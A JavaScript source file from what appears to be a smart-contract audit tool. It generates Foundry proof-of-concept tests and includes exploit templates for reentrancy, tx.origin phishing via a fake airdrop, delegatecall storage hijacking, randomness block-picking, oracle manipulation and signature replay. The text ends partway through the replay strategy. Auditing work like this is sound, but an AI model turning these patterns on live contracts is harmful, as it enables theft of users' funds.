/**
 * A Foundry test that tries to exploit one finding.
 *
 * The step after "the scanner says so" is "show me". A reviewer trusts a red
 * test more than any severity label. This writes the test an auditor would
 * start from: the contract deployed in setUp, the state the attack needs, the
 * attack itself, and an assertion on its effect. Run it, and either it passes
 * (the finding is real and now proven) or it fails (the finding is a false
 * positive, or the contract needs a setup this generator could not infer).
 *
 * Each vulnerability class has its own attack: a re-entering contract for
 * reentrancy, a phishing contract for tx.origin, a recipient that rejects
 * ether for an unchecked call, a storage-writing contract for delegatecall, a
 * block search for weak randomness, a list grown past the block gas limit for
 * an unbounded loop, a movable pool for a spot-price oracle, one signature
 * used twice for replay, exact arithmetic for division before multiplication,
 * and a wrap-around for pre-0.8 arithmetic. Where the attack and its effect
 * can be read from the source, the assertion is real and `asserts` is true.
 * Where they cannot, the place that needs a human is marked TODO and
 * `asserts` is false, because a test that passes without checking the effect
 * proves nothing.
 *
 * It reads the source text, not a compiler's output, so it is a strong first
 * draft rather than a guarantee: a test that does not compile, or fails, is
 * reported as exactly that.
 */

const CLASSES = [
  { kind: "reentrancy", ids: ["SAFE-0001"], re: /reentran/i },
  { kind: "tx-origin", ids: ["SAFE-0007"], re: /tx\.origin/i },
  { kind: "unchecked-call", ids: ["SAFE-0026"], re: /unchecked (low-level )?call|call return value|ignored (call|return)/i },
  { kind: "delegatecall", ids: ["SAFE-0028"], re: /delegatecall/i },
  { kind: "weak-randomness", ids: ["SAFE-0042", "SAFE-0043", "SAFE-0065"], re: /random|prevrandao|blockhash|predictable/i },
  { kind: "selfdestruct", ids: ["SAFE-0116"], re: /selfdestruct|suicide/i },
  { kind: "unbounded-loop", ids: ["SAFE-0038"], re: /unbounded|gas limit|denial of service|\bdos\b/i },
  { kind: "spot-oracle", ids: ["SAFE-0022", "SAFE-0101"], re: /oracle|spot price|getreserves|price manipulation/i },
  { kind: "signature-replay", ids: ["SAFE-0044", "SAFE-0045"], re: /replay|nonce|signature/i },
  { kind: "division-order", ids: ["SAFE-0017"], re: /division before multiplication|divide before multiply|precision loss/i },
  { kind: "overflow", ids: ["SAFE-0016"], re: /overflow|underflow/i },
  { kind: "access-control", ids: ["SAFE-0006", "SAFE-0053"], re: /access control|unprotected|missing (owner|auth|modifier)|anyone can|arbitrary (mint|burn)|privileged|unrestricted|onlyowner/i },
];

/** The attack classes the generator knows, in the order it tries them. */
export const KINDS = CLASSES.map((c) => c.kind);

export function kindOf(finding) {
  for (const c of CLASSES) if (c.ids.includes(finding.id)) return c.kind;
  const text = `${finding.title || ""} ${finding.category || ""}`;
  for (const c of CLASSES) if (c.re.test(text)) return c.kind;
  return "generic";
}

/** A Solidity literal of the right shape for a parameter type, for a scaffold. */
export function placeholder(type, name = "") {
  const t = String(type || "").trim();
  if (/\[\]$/.test(t)) return `new ${t.replace(/\[\]$/, "")}[](0)`;
  if (/^address(\s+payable)?$/.test(t)) {
    const who = /^_?(to|recipient|receiver|beneficiary|account|user|owner|newOwner|newAdmin|dst|who)$/i.test(name) ? "attacker" : "address(0xBEEF)";
    return /payable/.test(t) ? `payable(${who})` : who;
  }
  if (/^u?int\d*$/.test(t)) return /bps|fee|rate|percent/i.test(name) ? "10_000" : "1e18";
  if (t === "bool") return "true";
  if (/^bytes\d+$/.test(t)) return `${t}(0)`;
  if (t === "bytes") return '""';
  if (t === "string") return '""';
  if (/^[A-Z]\w*$/.test(t)) return `${t}(address(0xBEEF)) /* TODO a real ${t} */`;
  return `/* TODO ${t} */ ${t}(0)`;
}

/** Split a parameter list into {type, name} pairs. */
export function params(list) {
  const out = [];
  let depth = 0;
  let cur = "";
  for (const ch of String(list || "")) {
    if (ch === "(") depth++;
    if (ch === ")") depth--;
    if (ch === "," && depth === 0) { out.push(cur); cur = ""; continue; }
    cur += ch;
  }
  if (cur.trim()) out.push(cur);
  return out.map((p) => {
    const words = p.trim().replace(/\s+(memory|calldata|storage)\b/g, "").split(/\s+/);
    const name = words.length > 1 && /^[A-Za-z_$][\w$]*$/.test(words[words.length - 1]) ? words.pop() : "";
    return { type: words.join(" "), name };
  }).filter((p) => p.type);
}

const ident = (s) => String(s || "").replace(/[^\w$]/g, "") || "Target";
const esc = (s) => s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
const comment = (text, width = 96) => {
  const words = String(text || "").replace(/\s+/g, " ").trim().split(" ");
  const lines = [];
  let line = "";
  for (const w of words) {
    if ((line + " " + w).trim().length > width) { lines.push(line.trim()); line = w; } else line += " " + w;
  }
  if (line.trim()) lines.push(line.trim());
  return lines.map((l) => `/// ${l}`).join("\n");
};

/** What the generator can read about a contract from its source text. */
export function modelOf(contract, source) {
  const lines = String(source || "").split("\n");
  const slice = (a, b) => lines.slice(Math.max(0, a - 1), b).join("\n");
  const text = contract ? slice(contract.line, contract.endLine) : String(source || "");
  const fns = (contract ? contract.functions : []).map((f) => {
    const all = slice(f.line, f.endLine);
    const brace = all.indexOf("{");
    const header = brace >= 0 ? all.slice(0, brace) : all;
    const body = brace >= 0 ? all.slice(brace) : "";
    const ret = /\breturns\s*\(([^)]*)\)/.exec(header);
    return { ...f, header, body, ps: params(f.params), returns: ret ? params(ret[1]) : [] };
  });
  const pub = (re) => { const out = new Set(); let m; const r = new RegExp(re, "g"); while ((m = r.exec(text))) out.add(m[m.length - 1]); return out; };
  const inner = text.slice(text.indexOf("{") + 1);
  const uintMaps = pub(String.raw`mapping\s*\(\s*address\s*=>\s*uint\d*\s*\)\s*public\s+(\w+)`);
  return {
    /* balanceOf(address) can be called: a public mapping, a function, or an inherited ERC-20 or ERC-721. */
    hasBalanceOf: uintMaps.has("balanceOf") || /function\s+balanceOf\s*\(\s*address/.test(text) || ((contract && contract.inherits) || []).some((x) => /^(ERC20|ERC721|ERC1155)/.test(x) && !/1155/.test(x)),
    text,
    fns,
    callable: fns.filter((f) => f.kind === "function" && /external|public/.test(f.visibility || "") && f.implemented !== false),
    uintMaps,
    boolMaps: pub(String.raw`mapping\s*\(\s*address\s*=>\s*bool\s*\)\s*public\s+(\w+)`),
    publicVars: pub(String.raw`\b(?:address|uint\d*|int\d*|bool|bytes32)(?:\s+payable)?\s+public\s+(?:constant\s+|immutable\s+)?(\w+)`),
    constants: pub(String.raw`\bconstant\s+(\w+)`),
    firstVar: (/^\s*(?:address|uint\d*|bool|bytes32|mapping\s*\([^)]*\)|[A-Z]\w*)(?:\s+payable)?\s+(?:public\s+|internal\s+|private\s+)*\w+\s*(?:=[^;]*)?;/m.exec(inner) || [""])[0],
  };
}

/* The arguments of each `.transfer(` call in a body, split at top level. */
function transferArgs(body) {
  const out = [];
  const re = /\.transfer\s*\(/g;
  let m;
  while ((m = re.exec(body))) {
    let depth = 1;
    let i = m.index + m[0].length;
    let commas = 0;
    for (; i < body.length && depth; i++) {
      if (body[i] === "(") depth++;
      else if (body[i] === ")") depth--;
      else if (body[i] === "," && depth === 1) commas++;
    }
    out.push(commas + 1);
  }
  return out;
}
/** Ether leaves: a call with value, send, or one-argument transfer. */
const sendsTo = (body) => /\.call\s*\{\s*value\s*:|\.call\.value\(|\.send\s*\(/.test(body) || transferArgs(body).includes(1);
/** An ERC-20 leaves: transfer(to, amount). */
const sendsToken = (body) => transferArgs(body).includes(2);

/** Arguments for a call, with per-parameter overrides. */
function argList(fn, pick = () => null) {
  return fn.ps.map((p, i) => {
    const v = pick(p, i);
    return v == null ? placeholder(p.type, p.name) : v;
  }).join(", ");
}
const typed = (type, literal) => `${type === "uint" ? "uint256" : type}(${literal})`;
const W = (s) => `        ${s}`;
const addrTo = (who) => (p) => (/^address/.test(p.type) ? (/payable/.test(p.type) ? `payable(${who})` : who) : null);

/**
 * @param {object} p
 * @param {object} p.finding   a stored finding (id, sev, title, file, fn, detail, poc, explanation)
 * @param {object} p.contract  the outline entry of the contract that holds it
 * @param {object} p.fn        the outline entry of the function, when there is one
 * @param {string} p.importPath  how the test imports the contract
 * @param {string} p.pragma    the pragma line to use
 * @param {string} p.source    the whole file the contract is in
 * @returns {{kind: string, testName: string, asserts: boolean, function: string|null, source: string}}
 */
export function foundryTest({ finding, contract, fn, importPath, pragma = "pragma solidity ^0.8.20;", source = "", mode = "attack" }) {
  const C = ident(contract && contract.name);
  const m = modelOf(contract, source);
  const at = fn ? m.fns.find((f) => f.name === fn.name && f.line === fn.line) || null : null;
  const kind = kindOf(finding);
  const legacy = /pragma\s+solidity\s+[\^~>=<\s]*0\.[4-7]\./.test(pragma);
  const S = { helpers: [], pre: [], decl: [], setup: [], body: [], asserts: false, ctor: null, note: null, fn: at, token: null };

  /* A constructor that takes an ERC-20 gets a working one, funded into the target. */
  const ctor0 = m.fns.find((f) => f.kind === "constructor");
  const ifaceBody = (t) => (new RegExp(String.raw`interface\s+${esc(t)}\s*\{([^}]*)\}`).exec(source) || [])[1] || "";
  const tokenIface = ctor0 && ctor0.ps.map((p) => p.type).find((t) => /^[A-Z]\w*$/.test(t) && /\bbalanceOf\b/.test(ifaceBody(t)) && /\btransfer\s*\(/.test(ifaceBody(t)));
  if (tokenIface) {
    S.token = tokenIface;
    S.helpers.push(...MOCK_TOKEN);
    S.decl.push("    SaferICOMockToken internal token;");
    S.pre.push(W("token = new SaferICOMockToken();"));
    S.ctor = argList(ctor0, (p) => (p.type === tokenIface ? `${tokenIface}(address(token))` : null));
    S.funded = [W("token.mint(address(target), 1000e18); // the contract holds 1,000 tokens")];
  }

  if (mode === "liveness") {
    (LIVENESS[kind] || (() => {}))(S, { m, at, C, finding, legacy, source });
  } else {
    (STRATEGIES[kind] || STRATEGIES.generic)(S, { m, at, C, finding, legacy, source });
    if (!S.body.length) STRATEGIES.generic(S, { m, at });
  }

  const ctorFn = m.fns.find((f) => f.kind === "constructor");
  const ctorArgs = S.ctor != null ? S.ctor : ctorFn ? argList(ctorFn) : "";
  const ctorPayable = ctorFn && ctorFn.mutability === "payable";
  const used = S.fn || at;
  const testName = `test_${mode === "liveness" ? "still_works_" : ""}${ident(finding.id).replace(/-/g, "_")}_${used ? ident(used.name) : "contract"}`;

  const header = [
    "// SPDX-License-Identifier: UNLICENSED",
    pragma,
    "",
    ...(mode === "liveness" ? [
      `/// Generated by saferico-audit-mcp: after the ${kind} fix, the legitimate use of ${C} still works.`,
      "/// If this test fails, the fix broke the function it was meant to protect.",
    ] : [
      `/// Generated by saferico-audit-mcp: a ${kind} attack on ${C}.`,
      S.asserts
        ? "/// The assertions check the exploit's effect. If this test passes, the finding is proven exploitable."
        : "/// SCAFFOLD: the effect is not asserted yet. Fill in every TODO before treating a pass as proof.",
    ]),
    `/// Run: forge test --match-test ${testName} -vvvv`,
    "///",
    comment(`Finding ${finding.ref || ""} ${finding.id}: ${finding.title} (${finding.sev}) at ${finding.file}:${finding.line}${finding.fn ? ` in ${finding.fn}()` : ""}.`),
    ...(finding.detail ? [comment(`Why it fired: ${finding.detail}`)] : []),
    ...(S.note ? ["///", comment(S.note)] : []),
    "",
    'import "forge-std/Test.sol";',
    `import "${importPath}";`,
    "",
  ];

  const test = [
    `contract SaferICO_${C}_${ident(finding.ref || finding.id)}_Test is Test {`,
    `    ${C} internal target;`,
    ...S.decl,
    `    address internal owner = makeAddr("owner");`,
    `    address internal attacker = makeAddr("attacker");`,
    `    address internal victim = makeAddr("victim");`,
    "",
    "    function setUp() public {",
    "        vm.deal(attacker, 100 ether);",
    "        vm.deal(victim, 100 ether);",
    ...S.pre,
    "        vm.prank(owner);",
    `        target = new ${C}${ctorPayable ? "{value: 1 ether}" : ""}(${ctorArgs});${/TODO/.test(ctorArgs) ? " // TODO real constructor arguments" : ""}`,
    ...(S.funded || []),
    ...S.setup,
    "    }",
    "",
    `    function ${testName}() public {`,
    ...S.body,
    "    }",
    "",
    "    receive() external payable {}",
    "}",
    "",
  ];

  return { kind, testName, asserts: S.asserts, function: used ? used.name : null, source: [...header, ...S.helpers, ...test].join("\n") };
}

const pickFn = (m, at, test) => (at && at.kind === "function" && test(at) ? at : m.callable.find(test) || null);
const depositFn = (m) => m.callable.find((f) => f.mutability === "payable" && !f.ps.length && /\[\s*msg\.sender\s*\]\s*\+?=/.test(f.body))
  || m.callable.find((f) => f.mutability === "payable" && !f.ps.length);

const MOCK_TOKEN = [
  "/// A plain ERC-20 for the test: no fees, no hooks, anyone can mint.",
  "contract SaferICOMockToken {",
  "    mapping(address => uint256) public balanceOf;",
  "    mapping(address => mapping(address => uint256)) public allowance;",
  "    uint256 public totalSupply;",
  "    function decimals() external pure returns (uint8) { return 18; }",
  "    function mint(address to, uint256 a) external { balanceOf[to] += a; totalSupply += a; }",
  "    function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }",
  "    function transfer(address to, uint256 a) external returns (bool) {",
  "        require(balanceOf[msg.sender] >= a, \"balance\");",
  "        balanceOf[msg.sender] -= a;",
  "        balanceOf[to] += a;",
  "        return true;",
  "    }",
  "    function transferFrom(address f, address to, uint256 a) external returns (bool) {",
  "        require(balanceOf[f] >= a && allowance[f][msg.sender] >= a, \"allowance\");",
  "        allowance[f][msg.sender] -= a;",
  "        balanceOf[f] -= a;",
  "        balanceOf[to] += a;",
  "        return true;",
  "    }",
  "}",
  "",
];

/*
 * The other half of a verified fix: the people who are meant to use the
 * function still can. Each check sets `asserts` when it can say what a
 * legitimate call looks like; when it cannot, the fix is still reported, with
 * a note that this half was not checked.
 */
const LIVENESS = {
  "access-control": (S, c) => LIVENESS._owner(S, c, (x) => /^(mint|set|burn|withdraw|sweep|transferOwnership|changeOwner|initialize)/i.test(x.name) && !/view|pure/.test(x.mutability || "")),
  selfdestruct: (S, c) => LIVENESS._owner(S, c, (x) => /\bselfdestruct\s*\(|\bsuicide\s*\(/.test(x.body)),
  delegatecall(S, c) {
    S.helpers.push("contract Noop {", "    function noop() external {}", "}", "");
    S.body.push(W("Noop noop = new Noop();"));
    LIVENESS._owner(S, c, (x) => /\.delegatecall\s*\(/.test(x.body), (p) => (/^address/.test(p.type) ? "address(noop)" : p.type === "bytes" ? 'abi.encodeWithSignature("noop()")' : null));
  },
  "tx-origin": (S, c) => LIVENESS._owner(S, c, (x) => /tx\.origin/.test(x.body), addrTo("victim")),
  _owner(S, { m, at }, test, pick = () => null) {
    const f = pickFn(m, at, test);
    if (!f) return;
    S.fn = f;
    S.setup.push(W("vm.deal(address(target), 10 ether);"));
    const isBurn = /^burn/i.test(f.name);
    S.body.push(W("// The owner makes the same call the attacker made, and it goes through."), W("vm.prank(owner);"),
      W(`target.${ident(f.name)}${f.mutability === "payable" ? "{value: 1}" : ""}(${argList(f, (p) => pick(p) ?? (isBurn && /^address/.test(p.type) ? "owner" : isBurn && /^u?int/.test(p.type) ? "0" : null))});`));
    S.asserts = true;
  },
  reentrancy(S, { m, at }) {
    const w = pickFn(m, at, (f) => sendsTo(f.body) && !/view|pure/.test(f.mutability || ""));
    const d = depositFn(m);
    if (!w || !d) return;
    S.fn = w;
    S.body.push(W("// An honest user deposits and withdraws, from an ordinary account."), W("vm.prank(victim);"), W(`target.${ident(d.name)}{value: 1 ether}();`),
      W("vm.prank(victim);"), W(`target.${ident(w.name)}(${argList(w, (p) => (/^u?int/.test(p.type) ? "1 ether" : addrTo("victim")(p)))});`),
      W("assertEq(victim.balance, 100 ether, \"the honest user got their ether back\");"));
    S.asserts = true;
  },
  "unchecked-call"(S, { m, at }) {
    const f = pickFn(m, at, (x) => /\.call\s*[({.]/.test(x.body) && x.ps.some((p) => /^address/.test(p.type)));
    if (!f) return;
    S.fn = f;
    const credit = m.callable.find((x) => x !== f && x.ps.length === 2 && /^address/.test(x.ps[0].type) && /^u?int/.test(x.ps[1].type)
      && new RegExp(`\\[\\s*${esc(x.ps[0].name)}\\s*\\]\\s*\\+=`).test(x.body));
    S.setup.push(W("vm.deal(address(target), 10 ether);"));
    if (credit) S.setup.push(W(`target.${ident(credit.name)}(victim, 1 ether);`));
    S.body.push(W("// A payment to an ordinary account still goes through."), W(`target.${ident(f.name)}(${argList(f, addrTo("victim"))});`));
    if (credit) S.body.push(W("assertEq(victim.balance, 101 ether, \"the recipient was paid\");"));
    S.asserts = true;
  },
  overflow(S, { m, at }) {
    const f = pickFn(m, at, (x) => x.ps.some((p) => /^uint/.test(p.type)) && /\[\s*msg\.sender\s*\]\s*-=/.test(x.body));
    const dep = m.callable.find((x) => x !== f && x.ps.length === 1 && /^uint/.test(x.ps[0].type) && /\[\s*msg\.sender\s*\]\s*\+=/.test(x.body));
    if (!f || !dep) return;
    S.fn = f;
    S.body.push(W("// A user withdraws what they put in."), W("vm.prank(victim);"), W(`target.${ident(dep.name)}(5);`), W("vm.prank(victim);"),
      W(`target.${ident(f.name)}(${argList(f, (p) => (/^uint/.test(p.type) ? "5" : null))});`));
    S.asserts = true;
  },
  "division-order"(S, { m, at, source }) {
    const t = STRATEGIES["division-order"];
    t(S, { m, at, source });
    if (!S.asserts) return;
    S.body = S.body.map((l) => l.replace(/assertLt\(got, exact, "[^"]*"\);/, "assertEq(got, exact, \"the fee is exact to the unit\");"));
  },
};

const STRATEGIES = {
  /* Withdraw, re-entered from the receiving contract's receive(). */
  reentrancy(S, { m, at, C }) {
    const w = pickFn(m, at, (f) => sendsTo(f.body) && !/view|pure/.test(f.mutability || ""));
    if (!w) return;
    S.fn = w;
    const d = depositFn(m);
    const pick = (p) => (/^u?int/.test(p.type) ? "1 ether" : addrTo("address(this)")(p));
    const call = `target.${ident(w.name)}(${argList(w, pick)})`;
    S.helpers.push(
      "contract Reenter {",
      `    ${C} public target;`,
      "    uint256 public depth;",
      `    constructor(${C} t) { target = t; }`,
      "    function attack() external payable {",
      d ? `        target.${ident(d.name)}{value: msg.value}();` : `        // TODO pay in first if ${w.name}() pays out a balance`,
      `        ${call};`,
      "    }",
      "    receive() external payable {",
      `        if (depth < 20 && address(target).balance >= 1 ether) { depth++; ${call}; }`,
      "    }",
      "}",
      "",
    );
    if (d) S.setup.push(W("// Honest users have 10 ether in the contract."), W("vm.prank(victim);"), W(`target.${ident(d.name)}{value: 10 ether}();`));
    S.body.push(
      W("Reenter r = new Reenter(target);"),
      W("vm.prank(attacker);"),
      W("r.attack{value: 1 ether}();"),
      "",
      W("assertGt(r.depth(), 0, \"the target called back into the attacker before updating its books\");"),
      W("assertGt(address(r).balance, 1 ether, \"the attacker took out more than the 1 ether it put in\");"),
    );
    S.asserts = Boolean(d);
  },

  /* The owner is phished into calling the attacker's contract. */
  "tx-origin"(S, { m, at, C }) {
    const f = pickFn(m, at, (x) => /tx\.origin/.test(x.body));
    if (!f) return;
    S.fn = f;
    const call = `target.${ident(f.name)}(${argList(f, addrTo("address(this)"))})`;
    S.helpers.push(
      "contract Phish {",
      `    ${C} public target;`,
      `    constructor(${C} t) { target = t; }`,
      "    // Looks like an airdrop. The owner calls it, so tx.origin is the owner.",
      `    function claimAirdrop() external { ${call}; }`,
      "    receive() external payable {}",
      "}",
      "",
    );
    S.setup.push(W("vm.deal(address(target), 10 ether);"));
    S.body.push(W("Phish p = new Phish(target);"), W("// The owner signs a harmless-looking transaction to the attacker's contract."), W("vm.prank(owner, owner);"), W("p.claimAirdrop();"), "");
    const set = /\b(\w+)\s*=\s*(\w+)\s*;/.exec(f.body);
    if (sendsTo(f.body)) {
      S.body.push(W("assertEq(address(p).balance, 10 ether, \"the attacker's contract received the funds on the owner's authority\");"));
      S.asserts = true;
    } else if (sendsToken(f.body) && S.token) {
      S.body.push(W("assertEq(token.balanceOf(address(p)), 1000e18, \"the attacker's contract received the tokens on the owner's authority\");"));
      S.asserts = true;
    } else if (set && m.publicVars.has(set[1]) && f.ps.some((p) => p.name === set[2] && /^address/.test(p.type))) {
      S.body.push(W(`assertEq(target.${set[1]}(), address(p), "the attacker's contract took the owner's role");`));
      S.asserts = true;
    } else S.body.push(W("// TODO assert the owner-only effect the phishing call caused."));
  },

  /* A recipient that refuses ether: the failed payment is recorded as made. */
  "unchecked-call"(S, { m, at }) {
    const f = pickFn(m, at, (x) => /\.call\s*[({.]/.test(x.body) && x.ps.some((p) => /^address/.test(p.type)));
    if (!f) return;
    S.fn = f;
    S.helpers.push("contract Rejector {", "    receive() external payable { revert(\"no ether, thanks\"); }", "}", "");
    S.decl.push("    Rejector internal rej;");
    S.pre.push(W("rej = new Rejector();"));
    S.setup.push(W("vm.deal(address(target), 10 ether);"));
    const credit = m.callable.find((x) => x !== f && x.ps.length === 2 && /^address/.test(x.ps[0].type) && /^u?int/.test(x.ps[1].type)
      && new RegExp(`\\[\\s*${esc(x.ps[0].name)}\\s*\\]\\s*\\+=`).test(x.body));
    if (credit) S.setup.push(W("// The contract owes the recipient 1 ether."), W(`target.${ident(credit.name)}(address(rej), 1 ether);`));
    S.body.push(W("vm.prank(attacker);"), W(`target.${ident(f.name)}(${argList(f, addrTo("address(rej)"))});`), "",
      W("assertEq(address(rej).balance, 0, \"the payment failed\");"),
      W("assertEq(address(target).balance, 10 ether, \"no ether left the contract\");"));
    const who = (f.ps.find((p) => /^address/.test(p.type)) || {}).name;
    let state = 0;
    if (who) {
      const mark = new RegExp(`(\\w+)\\s*\\[\\s*${esc(who)}\\s*\\]\\s*=\\s*true`).exec(f.body);
      if (mark && m.boolMaps.has(mark[1])) { S.body.push(W(`assertTrue(target.${mark[1]}(address(rej)), "yet the contract records the payment as made");`)); state++; }
      const zero = new RegExp(`(\\w+)\\s*\\[\\s*${esc(who)}\\s*\\]\\s*=\\s*0\\s*;`).exec(f.body);
      if (zero && m.uintMaps.has(zero[1]) && credit) { S.body.push(W(`assertEq(target.${zero[1]}(address(rej)), 0, "and the debt is wiped although nothing was paid");`)); state++; }
    }
    if (!state) S.body.push(W("// TODO assert the state that wrongly records the payment as done."));
    S.asserts = state > 0;
  },

  /* Code the attacker chooses runs with the target's storage. */
  delegatecall(S, { m, at }) {
    const f = pickFn(m, at, (x) => /\.delegatecall\s*\(/.test(x.body) && x.ps.some((p) => /^address/.test(p.type)) && x.ps.some((p) => p.type === "bytes"));
    if (!f) return;
    S.fn = f;
    S.helpers.push("contract Hijack {", "    function pwn(address who) external {", "        assembly { sstore(0, who) }", "    }", "}", "");
    S.body.push(W("Hijack h = new Hijack();"), W("vm.prank(attacker);"),
      W(`target.${ident(f.name)}(${argList(f, (p) => (/^address/.test(p.type) ? "address(h)" : p.type === "bytes" ? 'abi.encodeWithSignature("pwn(address)", attacker)' : null))});`), "",
      W("assertEq(vm.load(address(target), bytes32(uint256(0))), bytes32(uint256(uint160(attacker))), \"the attacker's code wrote the target's storage\");"));
    const first = /^\s*address(?:\s+payable)?\s+public\s+(\w+)/.exec(m.firstVar);
    if (first) S.body.push(W(`assertEq(target.${first[1]}(), attacker, "so the attacker is now ${first[1]}");`));
    S.asserts = true;
  },

  /* The outcome depends only on block values, so the attacker picks the block. */
  "weak-randomness"(S, { m, at, C, source }) {
    const f = pickFn(m, at, (x) => /block\.(prevrandao|timestamp|difficulty|number)|blockhash/.test(x.body) && x.returns.length === 1 && /^address/.test(x.returns[0].type));
    const enter = m.callable.find((x) => /\.push\s*\(\s*msg\.sender\s*\)/.test(x.body) && x.ps.length === 0);
    if (!f || !enter) return;
    S.fn = f;
    const price = (/msg\.value\s*==\s*([\w. ]+?)\s*[,)]/.exec(enter.body) || [])[1] || "1 ether";
    const pay = enter.mutability === "payable" ? `{value: ${price}}` : "";
    S.helpers.push(
      "contract Picker {",
      `    ${C} public target;`,
      "    address public want;",
      `    constructor(${C} t, address w) { target = t; want = w; }`,
      `    function tryDraw() external { require(target.${ident(f.name)}(${argList(f)}) == want, "not this block"); }`,
      "}",
      "",
    );
    S.setup.push(
      W("// Four honest players and the attacker enter."),
      W("for (uint256 i = 1; i <= 4; i++) {"),
      W("    address p = address(uint160(0x1000 + i));"),
      W("    vm.deal(p, 10 ether);"),
      W("    vm.prank(p);"),
      W(`    target.${ident(enter.name)}${pay}();`),
      W("}"),
      W("vm.prank(attacker);"),
      W(`target.${ident(enter.name)}${pay}();`),
    );
    const randao = /prevrandao|difficulty/.test(source);
    S.body.push(
      W("// The attacker tries the draw in each block and keeps only the one it wins."),
      W("Picker picker = new Picker(target, attacker);"),
      W("bool won = false;"),
      W("for (uint256 i = 1; i <= 64 && !won; i++) {"),
      W("    vm.warp(1_700_000_000 + i);"),
      ...(randao ? [W("    vm.prevrandao(bytes32(i));")] : []),
      W("    try picker.tryDraw() { won = true; } catch {}"),
      W("}"),
      "",
      W("assertTrue(won, \"the attacker found a block where they win\");"),
    );
    S.asserts = true;
  },

  /* Anyone can destroy the contract and take its ether. */
  selfdestruct(S, { m, at }) {
    const f = pickFn(m, at, (x) => /\bselfdestruct\s*\(|\bsuicide\s*\(/.test(x.body));
    if (!f) return;
    S.fn = f;
    S.setup.push(W("vm.deal(address(target), 10 ether);"));
    S.body.push(W("uint256 before = attacker.balance;"), W("vm.prank(attacker);"), W(`target.${ident(f.name)}(${argList(f, addrTo("attacker"))});`), "",
      W("assertEq(address(target).balance, 0, \"an outsider emptied the contract\");"));
    if (/selfdestruct\s*\(\s*(payable\s*\()?\s*msg\.sender/.test(f.body) || f.ps.some((p) => /^address/.test(p.type))) {
      S.body.push(W("assertEq(attacker.balance, before + 10 ether, \"and the ether went to the attacker\");"));
    }
    S.asserts = true;
  },

  /* Grow the list until the loop no longer fits in a block. */
  "unbounded-loop"(S, { m, at }) {
    const f = pickFn(m, at, (x) => /\bfor\s*\([^;]*;[^;]*\.length/.test(x.body));
    if (!f) return;
    const grow = m.callable.find((x) => x !== f && /\.push\s*\(/.test(x.body) && x.ps.every((p) => /^(u?int\d*|address|bool)$/.test(p.type)));
    if (!grow) return;
    S.fn = f;
    const pay = grow.mutability === "payable" ? "{value: 1}" : "";
    S.note = "Ethereum mainnet's block gas limit is 30 million. Once the list is long enough, the loop costs more than a whole block and the function can never run again.";
    S.body.push(
      W("// Anyone can add entries. 3,000 throwaway addresses join."),
      W("for (uint256 i = 0; i < 3000; i++) {"),
      W("    address p = address(uint160(0x100000 + i));"),
      ...(pay ? [W("    vm.deal(p, 1);")] : []),
      W("    vm.prank(p);"),
      W(`    target.${ident(grow.name)}${pay}(${argList(grow, (p) => (/^address/.test(p.type) ? "p" : null))});`),
      W("}"),
      "",
      W(`(bool ok, ) = address(target).call{gas: 30_000_000${f.mutability === "payable" ? ", value: 1 ether" : ""}}(abi.encodeWithSelector(target.${ident(f.name)}.selector${f.ps.length ? `, ${argList(f)}` : ""}));`),
      W(`assertTrue(!ok, "${f.name}() no longer fits in a block, so it is frozen for everyone");`),
    );
    S.asserts = true;
  },

  /* The price follows reserves that one swap in the same block can move. */
  "spot-oracle"(S, { m, at, source }) {
    const iface = (/interface\s+(\w+)\s*\{[^}]*getReserves/.exec(source) || [])[1];
    const ctorFn = m.fns.find((x) => x.kind === "constructor");
    const f = pickFn(m, at, (x) => /\b(view)\b/.test(x.mutability || "") && x.returns.length === 1 && /^u?int/.test(x.returns[0].type) && x.ps.every((p) => /^u?int/.test(p.type)));
    if (!iface || !f || !ctorFn || !ctorFn.ps.some((p) => p.type === iface)) return;
    S.fn = f;
    S.helpers.push(
      "contract MovablePool {",
      "    uint112 internal r0;",
      "    uint112 internal r1;",
      "    function set(uint112 a, uint112 b) external { r0 = a; r1 = b; }",
      "    function getReserves() external view returns (uint112, uint112, uint32) { return (r0, r1, uint32(block.timestamp)); }",
      "}",
      "",
    );
    S.decl.push("    MovablePool internal pool;");
    S.pre.push(W("pool = new MovablePool();"), W("pool.set(1000e18, 1000e18);"));
    S.ctor = argList(ctorFn, (p) => (p.type === iface ? `${iface}(address(pool))` : null));
    S.note = "MovablePool stands in for the AMM pair. On a real pool, the second set of reserves is what one large swap, paid for with a flash loan, produces inside a single transaction.";
    const args = argList(f);
    S.body.push(
      W(`uint256 fair = target.${ident(f.name)}(${args});`),
      W("// One large swap in the same transaction: token0 floods in, token1 drains out."),
      W("pool.set(10e18, 100_000e18);"),
      W(`uint256 moved = target.${ident(f.name)}(${args});`),
      "",
      W("assertGt(moved, fair * 100, \"one swap moved the price the contract trusts by more than 100x\");"),
    );
    S.asserts = true;
  },

  /* One signature, used twice. */
  "signature-replay"(S, { m, at }) {
    const f = pickFn(m, at, (x) => /ecrecover|\brecover\s*\(/.test(x.body) && x.ps.some((p) => p.type === "bytes"));
    const ctorFn = m.fns.find((x) => x.kind === "constructor");
    if (!f || !ctorFn || !ctorFn.ps.some((p) => /^address/.test(p.type) && /sign/i.test(p.name))) return;
    const at0 = f.body.search(/keccak256\s*\(\s*abi\.encodePacked\s*\(/);
    if (at0 < 0 || /\\x19|Ethereum Signed Message|toEthSigned|_hashTypedData|DOMAIN_SEPARATOR/.test(f.body)) return;
    let depth = 0;
    let i = f.body.indexOf("(", at0);
    for (; i < f.body.length; i++) { if (f.body[i] === "(") depth++; if (f.body[i] === ")" && --depth === 0) break; }
    let hash = f.body.slice(at0, i + 1);
    const values = {};
    for (const p of f.ps) if (/^u?int/.test(p.type)) values[p.name] = typed(p.type, "1e18");
    hash = hash.replace(/\bmsg\.sender\b/g, "attacker");
    for (const [k, v] of Object.entries(values)) hash = hash.replace(new RegExp(`\\b${esc(k)}\\b`, "g"), v);
    if (/\b(nonce|nonces|block\.chainid|address\(this\))\b/.test(hash)) return;
    S.fn = f;
    S.ctor = argList(ctorFn, (p) => (/^address/.test(p.type) && /sign/i.test(p.name) ? "vm.addr(SIGNER_KEY)" : null));
    S.decl.push("    uint256 internal constant SIGNER_KEY = 0xA11CE;");
    const callArgs = argList(f, (p) => (p.type === "bytes" ? "sig" : /^u?int/.test(p.type) ? values[p.name] : null));
    S.body.push(
      W("// The signer approves one claim for the attacker."),
      W(`(uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_KEY, ${hash});`),
      W("bytes memory sig = abi.encodePacked(r, s, v);"),
